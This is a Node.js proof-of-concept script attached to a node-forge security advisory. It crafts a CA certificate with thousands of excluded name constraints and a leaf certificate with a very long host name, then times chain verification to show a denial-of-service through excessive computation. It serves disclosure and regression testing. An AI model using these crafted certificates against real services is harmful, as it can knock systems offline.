// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-54mv-5qqw-jjmg
//
// @manus-pi
//
// Regression tests: tests/unit/x509.js ("should only scan long host names
// once").
//
// Run: node tests/pocs/ghsa-54mv-5qqw-jjmg.js <k> <l> [excluded|noc]
//   e.g. 128000 1000000 excluded (seconds in 1.4.5)

'use strict';

const forge = require(process.env.FORGE_PATH || '../..');
const pki = forge.pki;
const asn1 = forge.asn1;

function makeExcludedConstraints(k, base) {
  const trees = new Array(k);
  for(let i = 0; i < k; ++i) {
    trees[i] = asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [
      asn1.create(asn1.Class.CONTEXT_SPECIFIC, 2, false, base)
    ]);
  }
  return {
    id: '2.5.29.30',
    critical: false,
    value: asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [
      asn1.create(asn1.Class.CONTEXT_SPECIFIC, 1, true, trees)
    ])
  };
}

function makeCert(subjectKeys, signingKey, subject, issuer, serial, extensions) {
  const cert = pki.createCertificate();
  cert.publicKey = subjectKeys.publicKey;
  cert.serialNumber = serial;
  cert.validity.notBefore = new Date(Date.now() - 60 * 60 * 1000);
  cert.validity.notAfter = new Date(Date.now() + 60 * 60 * 1000);
  cert.setSubject(subject);
  cert.setIssuer(issuer);
  cert.setExtensions(extensions);
  cert.sign(signingKey, forge.md.sha256.create());
  return pki.certificateFromPem(pki.certificateToPem(cert));
}

function main() {
  const k = parseInt(process.argv[2] || '16000', 10);
  const l = parseInt(process.argv[3] || '200000', 10);
  const mode = process.argv[4] || 'excluded';
  if(!Number.isInteger(k) || k < 0 || !Number.isInteger(l) || l < 1 ||
    !['excluded', 'noc'].includes(mode)) {
    throw new Error('usage: node poc.js <k> <l> [excluded|noc]');
  }

  const caKeys = pki.rsa.generateKeyPair(1024);
  const leafKeys = pki.rsa.generateKeyPair(1024);

  const caName = [{name: 'commonName', value: 'Fake Excluded CA'}];
  const caExts = [
    {name: 'basicConstraints', cA: true},
    {name: 'keyUsage', keyCertSign: true, cRLSign: true}
  ];
  if(mode === 'excluded') {
    caExts.push(makeExcludedConstraints(k, 'x'));
  }
  const ca = makeCert(caKeys, caKeys.privateKey, caName, caName, '01', caExts);

  const cn = 'a'.repeat(l) + '.example.com';
  const leafName = [{name: 'commonName', value: cn}];
  const leaf = makeCert(leafKeys, caKeys.privateKey, leafName, caName, '02', [
    {name: 'basicConstraints', cA: false}
  ]);

  const store = pki.createCaStore([]);
  const t0 = process.hrtime.bigint();
  let outcome;
  try {
    outcome = 'accepted:' + pki.verifyCertificateChain(store, [leaf, ca]);
  } catch(e) {
    outcome = 'rejected:' + (e.error || e.message);
  }
  const ms = Number(process.hrtime.bigint() - t0) / 1e6;

  console.log(JSON.stringify({
    mode,
    k,
    l,
    verify_ms: +ms.toFixed(2),
    outcome
  }));
}

main();
